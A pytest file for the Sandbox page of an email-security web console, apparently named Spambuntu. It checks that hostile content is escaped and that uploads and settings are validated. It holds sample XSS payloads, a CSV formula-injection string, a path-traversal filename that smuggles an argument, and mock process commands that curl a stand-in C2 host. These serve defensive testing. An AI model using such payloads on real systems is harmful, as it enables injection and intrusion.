"""Page Sandbox de la console : liste, rapport (contenu hostile échappé), exports, dépôt, réglages, workers."""
import base64
import io
import json
import re

import pytest

import spambuntu_sandbox_report as rep
from pages import sandbox as page
from test_sandbox_report import SHA, guest, png
from test_webui import auth, web  # noqa: F401  (fixtures)

import spambuntu_audit as audit  # noqa: E402  (chemin ajouté par test_webui)

EVIL = "<img src=x onerror=alert(1)>"


def analysis(report=None, **over):
    data = {"id": 7, "sha256": SHA, "name": EVIL + ".docm", "kind": "office", "size": 2048, "source": "courrier", "actor": "", "state": "fini", "created": 1798200000, "started": 1798200001,
            "finished": 1798200100, "duration_ms": 61500, "engine": "qemu-tcg", "image": "20261225-0a1b2c3d", "score": 95, "verdict": "malicious", "summary": "Le document lance un programme", "error": "",
            "worker": 1, "worker_name": "w1", "attempts": 1, "priority": 0, "has_sample": True, "has_preview": True, "ai": None,
            "links": [{"qid": "ABCDEF12", "created": 1798200000, "sender": EVIL, "rcpts": ["marie@exemple.fr"], "state": "gardé", "reason": EVIL, "closed": 1, "name": "a"}]}
    if report:
        r = rep.clean(report)
        data["report"] = {**r, "behaviors": rep.behaviors_of(r), "attack": rep.attack_of(r), "indicators": rep.indicators(r)}
    return {**data, **over}


@pytest.fixture
def ui(auth, tmp_path):  # noqa: F811
    auth.calls, auth.answers = [], {}
    app = auth.app
    app.config.update(CONSOLE_DIR=str(tmp_path / "console"), CONF_DIR=str(tmp_path / "conf"), MAIL_CONF=str(tmp_path / "mail.json"))
    (tmp_path / "console").mkdir(exist_ok=True)

    def runner(program, args, timeout):
        auth.calls.append((program, args))
        if args[0] == "submit":
            auth.uploaded = open(args[args.index("--file") + 1], "rb").read()
        return auth.answers.get(args[0], {"ok": True})
    app.config["TOOL_RUNNER"] = runner
    auth.answers["list"] = {"ok": True, "analyses": [], "total": 0, "per_page": 50, "alive": 1, "counts": {}}
    auth.answers["workers"] = {"ok": True, "workers": [], "pairing": None}
    auth.dir = tmp_path
    return auth


def text(ui, path, status=200):
    r = ui.client.get(path)
    assert r.status_code == status, path
    return r.get_data(as_text=True)


def test_list_filters_are_passed_as_separate_checked_arguments(ui):
    row = {**{k: v for k, v in analysis().items() if k not in ("links", "report")}, "links": 2, "sender": EVIL, "message_state": "gardé"}
    ui.answers["list"].update(analyses=[row, {**row, "id": 8, "state": "échec", "verdict": "", "score": None, "error": "panne"}, {**row, "id": 9, "state": "attente", "verdict": "", "score": None, "links": 0}],
                              total=120, counts={"malicious": 3, "late": 1})
    html = text(ui, "/sandbox?q=--verdict+x&verdict=malicious&jours=7&page=2")
    assert ui.calls[-1] == ("spambuntu-sandboxctl", ["list", "--days", "7", "--page", "2", "--verdict", "malicious", "--text=--verdict x"])
    assert EVIL not in html and "&lt;img" in html and "Gardé en quarantaine" in html and "Analyse impossible" in html and "En attente d&#39;un worker" in html and "livré(s) avant le verdict" in html
    text(ui, "/sandbox?verdict=pirate&jours=99999&page=-4")
    assert ui.calls[-1][1] == ["list", "--days", "30", "--page", "1"]


def test_empty_disabled_and_broken_states_say_what_to_do(ui):
    assert "Le sandbox est désactivé" in text(ui, "/sandbox")
    (ui.dir / "conf").mkdir()
    (ui.dir / "conf" / "sandbox.json").write_text('{"mode": "enforce"}')
    assert "Seule l'analyse statique" in text(ui, "/sandbox").replace("&#39;", "'")
    (ui.dir / "conf" / "sandbox.json").write_text('{"mode": "enforce", "detonation": true}')
    ui.answers["list"]["alive"] = 0
    assert "Aucun worker ne répond" in text(ui, "/sandbox")
    ui.answers["list"] = {"ok": False, "error": "Base du sandbox indisponible"}
    assert "Base du sandbox indisponible" in text(ui, "/sandbox")


def test_report_shows_everything_and_escapes_hostile_content(ui):
    report = guest(behaviors=[{"id": "doc_spawns_process", "t": 5, "evidence": [EVIL, "curl http://c2.exemple.com/a"], "member": EVIL}], notes=[EVIL],
                   processes=[{"pid": 5, "ppid": 1, "cmd": "sh " + EVIL, "t": 1}, {"pid": 6, "ppid": 5, "cmd": "curl http://c2.exemple.com/", "t": 2}, {"pid": 7, "ppid": 0, "cmd": "calc", "t": 3, "simulated": True}],
                   members=[{"path": EVIL, "kind": "script", "size": 1, "sha256": "", "scenario": "analysé"}], code=[{"title": EVIL, "language": "vba", "text": "</pre><script>alert(1)</script>"}])
    ui.answers["report"] = {"ok": True, "analysis": analysis(report, ai={"used": True, "opinion": "malicious", "confidence": 0.9, "threat": "dropper", "summary": EVIL, "evidence": [EVIL], "points": 20, "model": "m", "shadow": False})}
    html = text(ui, "/sandbox/analyse/7")
    assert "<img src=x" not in html and "<script>alert" not in html and "style=" not in html.split("<main")[1]
    for wanted in ("Le document lance un programme", "T1204.002", "https://attack.mitre.org/techniques/T1204/002/", "hxxp://c2.exemple.com", "depth-1", "non lancée", "Résumé par l", "ajoute 20 points", "1 min 1 s",
                   "/quarantaine/message/ABCDEF12", "QEMU (émulation logicielle)", "apercu.png", "Relancer"):
        assert wanted in html, wanted
    assert "http://c2.exemple.com" not in html


@pytest.mark.parametrize("over,wanted", [({"state": "attente", "verdict": "", "score": None}, "La détonation est désactivée"), ({"state": "cours", "verdict": "", "score": None}, "ouvert dans une machine isolée"),
                                         ({"state": "échec", "verdict": "", "score": None, "error": "worker en panne"}, "worker en panne")])
def test_unfinished_and_failed_analyses(ui, over, wanted):
    ui.answers["report"] = {"ok": True, "analysis": analysis(**over)}
    assert wanted in text(ui, "/sandbox/analyse/7")


def test_missing_analysis_or_service(ui):
    ui.answers["report"] = {"ok": False, "error": "Analyse introuvable"}
    text(ui, "/sandbox/analyse/7", 404)
    ui.answers["report"] = {"ok": False, "error": "Le service ne répond pas"}
    text(ui, "/sandbox/analyse/7", 503)
    text(ui, "/sandbox/analyse/abc", 404)


def test_exports(ui):
    ui.answers["report"] = {"ok": True, "analysis": analysis(guest(urls=["http://c2.exemple.com/a?b=1"]))}
    r = ui.client.get("/sandbox/analyse/7/indicateurs.json")
    data = json.loads(r.data)
    assert data["indicators"]["domains"] == ["c2.exemple.com"] and "attachment" in r.headers["Content-Disposition"] and data["attack"]
    assert "domaine;c2.exemple.com;7;malicious" in ui.client.get("/sandbox/analyse/7/indicateurs.csv").get_data(as_text=True)
    assert page.csv_cell("=cmd|' /C calc'!A0").startswith("'=") and page.csv_cell("a.fr") == "a.fr"
    text(ui, "/sandbox/analyse/7/indicateurs.exe", 404)


def test_preview_is_rebuilt_and_never_served_as_anything_else(ui):
    ui.answers["preview"] = {"ok": True, "png": base64.b64encode(png()).decode()}
    r = ui.client.get("/sandbox/analyse/7/apercu.png")
    assert r.mimetype == "image/png" and r.headers["X-Content-Type-Options"] == "nosniff" and b"script" not in r.data
    for bad in ("", "%%", base64.b64encode(b"<svg onload=alert(1)>").decode()):
        ui.answers["preview"] = {"ok": True, "png": bad}
        assert ui.client.get("/sandbox/analyse/7/apercu.png").status_code == 404


def test_upload_goes_through_a_private_file_removed_afterwards(ui):
    ui.answers["submit"] = {"ok": True, "id": 12, "known": False}
    r = ui.client.post("/sandbox/deposer", data={"csrf_token": ui.token, "file": (io.BytesIO(b"contenu"), "../../--actor pirate.exe")}, content_type="multipart/form-data")
    assert r.status_code == 302 and r.headers["Location"].endswith("/sandbox/analyse/12") and ui.uploaded == b"contenu"
    args = ui.calls[-1][1]
    assert args[1] == "actor pirate.exe" and re.fullmatch(r"[0-9a-f]{32}\.depot", args[3].rsplit("/", 1)[1]) and args[4:] == ["--actor", "admin"]
    assert list((ui.dir / "console" / "sandbox-depot").iterdir()) == []
    assert ui.client.post("/sandbox/deposer", data={"csrf_token": ui.token}).headers["Location"].endswith("/sandbox")
    assert ui.client.post("/sandbox/deposer", data={"file": (io.BytesIO(b"x"), "x")}).status_code == 403


FORM = {"mode": "enforce", "detonation": "on", "detonate_types": ["pdf", "office"], "eligible_types": ["pdf"], "archive_passwords": "on", "hold": "hold", "hold_minutes": "12", "hold_expired": "keep", "hold_keep": "malicious",
        "suspicious_at": "60", "malicious_at": "95", "max_file_mb": "20", "max_parts": "30", "max_archive_depth": "2", "max_archive_members": "200", "max_expand_mb": "100", "cache_ttl_hours": "24", "detonate_seconds": "90",
        "report_days": "90", "sample_days": "7"}


def test_settings_are_validated_then_handed_to_the_root_unit(ui):
    r = ui.client.post("/sandbox/reglages", data={**FORM, "csrf_token": ui.token})
    assert r.status_code == 302 and ui.started == ["spambuntu-config-apply.service"]
    request = json.loads((ui.dir / "console" / "sandbox-request.json").read_text())
    assert request["hold_minutes"] == 12 and request["detonate_types"] == ["pdf", "office"] and request["ai_summary"] is False and request["archive_passwords"] is True and request["outbound"] is False
    html = text(ui, "/sandbox/reglages")
    assert "Analyser aussi le courrier sortant" in html
    assert 'value="12"' in html and "en cours d'application" in html.replace("&#39;", "'")


@pytest.mark.parametrize("change,message", [({"hold_minutes": "9999"}, "Durée de rétention"), ({"suspicious_at": "95"}, "inférieur"), ({"mode": "x"}, "Mode"), ({"detonate_types": []}, "au moins un type"), ({"report_days": "abc"}, "Conservation des rapports")])
def test_refused_settings_keep_what_was_typed(ui, change, message):
    r = ui.client.post("/sandbox/reglages", data={**FORM, "sample_days": "11", **change, "csrf_token": ui.token})
    html = r.get_data(as_text=True)
    assert r.status_code == 422 and message in html and 'value="11"' in html and ui.started == []


def test_pairing_code_is_shown_once_and_never_cached(ui):
    (ui.dir / "conf").mkdir()
    (ui.dir / "conf" / "sandbox.json").write_text('{"mode": "enforce", "detonation": true}')
    ui.answers["pair"] = {"ok": True, "code": "ABCD-EFGH", "expires": 1798200000}
    r = ui.client.post("/sandbox/workers/appairer", data={"csrf_token": ui.token})
    html = r.get_data(as_text=True)
    assert "ABCD-EFGH" in html and "spambuntu-sandbox pair --gateway localhost" in html and r.headers["Cache-Control"] == "no-store"
    assert "ABCD-EFGH" not in text(ui, "/sandbox/workers")


def test_workers_states_and_revocation(ui):
    base = {"name": EVIL, "created": 1, "last_seen": 1798200000, "revoked": 0, "address": "10.0.0.2", "done": 3, "busy": 0, "online": True, "info": {"engine": "qemu-tcg", "image": "i", "slots": 1, "memory_mb": 1024, "version": "0.4.0", "error": ""}}
    ui.answers["workers"]["workers"] = [{**base, "id": 1}, {**base, "id": 2, "online": False}, {**base, "id": 3, "info": {**base["info"], "engine": "", "error": "Aucune image"}}, {**base, "id": 4, "revoked": 5, "online": False}]
    html = text(ui, "/sandbox/workers")
    assert EVIL not in html and all(w in html for w in ("Disponible", "Ne répond pas", "Ne peut pas analyser", "Aucune image", "Révoqué", "vhv.enable"))
    ui.client.post("/sandbox/workers/1/revoquer", data={"csrf_token": ui.token})
    assert ui.calls[-1][1][0] != "revoke"                                                             # confirmation manquante
    ui.client.post("/sandbox/workers/1/revoquer", data={"csrf_token": ui.token, "confirm": "on"})
    assert ui.calls[-1][1] == ["revoke", "1"]
    assert ui.client.post("/sandbox/workers/1/detruire", data={"csrf_token": ui.token}).status_code == 404


def test_workers_show_their_version_and_what_the_update_became(ui):
    base = {"name": "w", "created": 1, "last_seen": 1798200000, "revoked": 0, "address": "10.0.0.2", "done": 3, "busy": 0, "online": True, "updated_at": 1798200000, "update_message": "",
            "version": "0.4.0-rc.1", "info": {"engine": "kvm", "image": "i", "slots": 1, "memory_mb": 1024, "error": ""}}
    shown = {"current": "À jour", "pending": "Pas à jour", "updating": "Mise à jour en cours", "failed": "Échec de la mise à jour"}
    for due in (True, False):
        for state, words in shown.items():
            ui.answers["workers"] = {"ok": True, "pairing": None, "version": "0.4.0-rc.2.dev.20261225191533.gf620152", "follow": due,
                                     "workers": [{**base, "id": 1, "update": state, "update_due": due, "update_message": EVIL if state == "failed" else ""}]}
            html = text(ui, "/sandbox/workers")
            assert words in html and not any(w in html for k, w in shown.items() if k != state) and "0.4.0-rc.1" in html and EVIL not in html
            assert ("mettre-a-jour" in html) == (state == "failed" or state == "pending" and not due)
            assert ("0.4.0-rc.2, modification f620152" in html) == (state != "current") and "dev.2026" not in html
    ui.answers["workers"]["workers"] = [{**base, "id": 1, "update": "current", "update_due": True, "update_message": "Appairez-le de nouveau", "info": {**base["info"], "update": {"state": "failed"}}}]
    html = text(ui, "/sandbox/workers")
    assert "À jour" in html and "ne pourra pas suivre la prochaine version" in html and "Appairez-le de nouveau" in html
    seen = []
    ui.app.config["AUDIT_HOOK"] = None
    ui.app.config["AUDIT_RUNNER"] = lambda action, data: seen.extend(data["entries"]) or {"ok": True}
    assert ui.client.post("/sandbox/workers/1/mettre-a-jour", data={"csrf_token": ui.token}).status_code == 302
    assert ui.calls[-1][1][:2] == ["update-worker", "1"] and "--actor" in ui.calls[-1][1]
    for action in ("revoquer", "retirer"):
        ui.client.post(f"/sandbox/workers/1/{action}", data={"csrf_token": ui.token, "confirm": "on"})
    names = [e["event"] for e in seen]
    assert names == ["sandbox.update_worker", "sandbox.revoke", "sandbox.forget"] and all(audit.EVENT_RE.fullmatch(n) and n in audit.LABELS for n in names)       # sinon l'action ne laisse pas de trace


def test_process_tree_survives_loops_and_orphans():
    p = lambda pid, ppid: {"pid": pid, "ppid": ppid, "cmd": str(pid), "t": pid, "ok": True}  # noqa: E731
    assert [(x["pid"], x["depth"]) for x in page.process_tree([p(2, 1), p(3, 2), p(4, 99)])] == [(2, 0), (3, 1), (4, 0)]
    assert len(page.process_tree([p(1, 1), p(1, 1)])) == 1 and len(page.process_tree([p(i, i - 1) for i in range(2, 200)])) == 198
    assert len(page.process_tree([p(1, 2), p(2, 1)])) == 2


# --------------------------------------------------------------------------- pages voisines : une seule version des faits

def enabled(ui, **attachments):
    (ui.dir / "conf").mkdir(exist_ok=True)
    (ui.dir / "conf" / "sandbox.json").write_text(json.dumps({"mode": "enforce", "detonation": True}))
    (ui.dir / "conf" / "attachments.json").write_text(json.dumps(attachments))


def test_quarantine_page_leads_to_every_report_about_the_message(ui):
    message = {"id": "ABCDEF12", "class": "admin", "danger": ["Pièce jointe suspecte (sandbox) : x"], "score": 1.0, "reject_limit": 15, "sender": "a@b.fr", "from_addr": "a@b.fr", "auth": False, "size": 1,
               "recipients": ["marie@exemple.fr"], "served": {}, "arrived": 1798200000, "headers": {k: "" for k in ("from", "to", "reply_to", "subject", "date", "message_id", "return_path")}, "symbols": [],
               "ai": "", "ai_flags": [], "rule": "", "folder": "sandbox", "folder_name": "Retenu par le sandbox", "folder_access": "admin", "class_scores": {}, "notes": [], "sandbox_analysis": 7,
               "preview": {"text": "", "truncated": False, "attachments": [], "links": [], "skipped": False}}
    ui.app.config["QUARANTINE_RUNNER"] = lambda args: {"ok": True, "message": message}
    rows = [{"id": 7, "name": "a.html", "state": "fini", "verdict": "suspicious", "score": 75}, {"id": 8, "name": EVIL, "state": "fini", "verdict": "clean", "score": 0},
            {"id": 9, "name": "c.pdf", "state": "cours", "verdict": "", "score": None}, {"id": 10, "name": "d.pdf", "state": "échec", "verdict": "", "score": None}]
    ui.answers["lookup"] = {"ok": True, "analyses": rows}
    html = text(ui, "/quarantaine/message/ABCDEF12")
    assert "/sandbox/analyse/7" in html and not any(c[1][0] == "lookup" for c in ui.calls)                    # détonation inactive : rien de plus à demander
    enabled(ui)
    html = text(ui, "/quarantaine/message/ABCDEF12")
    assert ("spambuntu-sandboxctl", ["lookup", "--qid", "ABCDEF12", "--arrived", "1798200000"]) in ui.calls and html.count("/sandbox/analyse/7") == 1
    assert all(t in html for t in ("rien d&#39;anormal", "analyse en cours", "analyse impossible", "/sandbox/analyse/8")) and EVIL not in html


def test_attachment_test_shows_what_the_sandbox_already_saw(ui):
    enabled(ui)
    digest = "a" * 64
    node = {"path": "a.html", "depth": 0, "name": "a.html", "size": 3, "sha256": digest, "kind": "html", "family": "html", "score": 0, "verdict": "clean", "findings": [], "yara": [], "action": "allow"}
    ui.app.config["FILED_CLIENT"] = lambda path, **k: {"ok": True, "status": "ok", "enabled": True, "yara": {"enabled": True, "rules": 1, "errors": []}, "cache": 0, "clamav": False} if path != "/test" else {
        "ok": True, "verdict": "clean", "score": 0, "threat": "", "action": "allow", "reasons": [], "symbols": [], "files": [node], "count": 1, "ms": 1, "incomplete": "", "clamav_error": ""}
    ui.answers["lookup"] = {"ok": True, "analyses": [{"id": 5, "sha256": digest, "name": "a.html", "state": "fini", "verdict": "suspicious", "score": 75, "summary": "Demande un mot de passe"}]}
    r = ui.client.post("/pieces-jointes/essai", data={"csrf_token": ui.token, "file": (io.BytesIO(b"abc"), "a.html")}, content_type="multipart/form-data")
    html = r.get_data(as_text=True)
    assert r.status_code == 200 and "Déjà ouvert, suspect : Demande un mot de passe" in html and "/sandbox/analyse/5" in html
    assert "Déjà jugé suspect (75/100)" in html


@pytest.mark.parametrize("key,expected", [("allowed_hashes", "Empreinte autorisée"), ("blocked_hashes", "Empreinte interdite")])
def test_report_recalls_the_attachment_policy(ui, key, expected):
    ui.answers["report"] = {"ok": True, "analysis": analysis(guest())}
    assert "Empreinte autorisée" not in text(ui, "/sandbox/analyse/7") and "Empreinte interdite" not in text(ui, "/sandbox/analyse/7")
    enabled(ui, **{key: [{"sha256": SHA, "note": ""}]})
    assert expected in text(ui, "/sandbox/analyse/7") and "onglet=empreintes" in text(ui, "/sandbox/analyse/7")
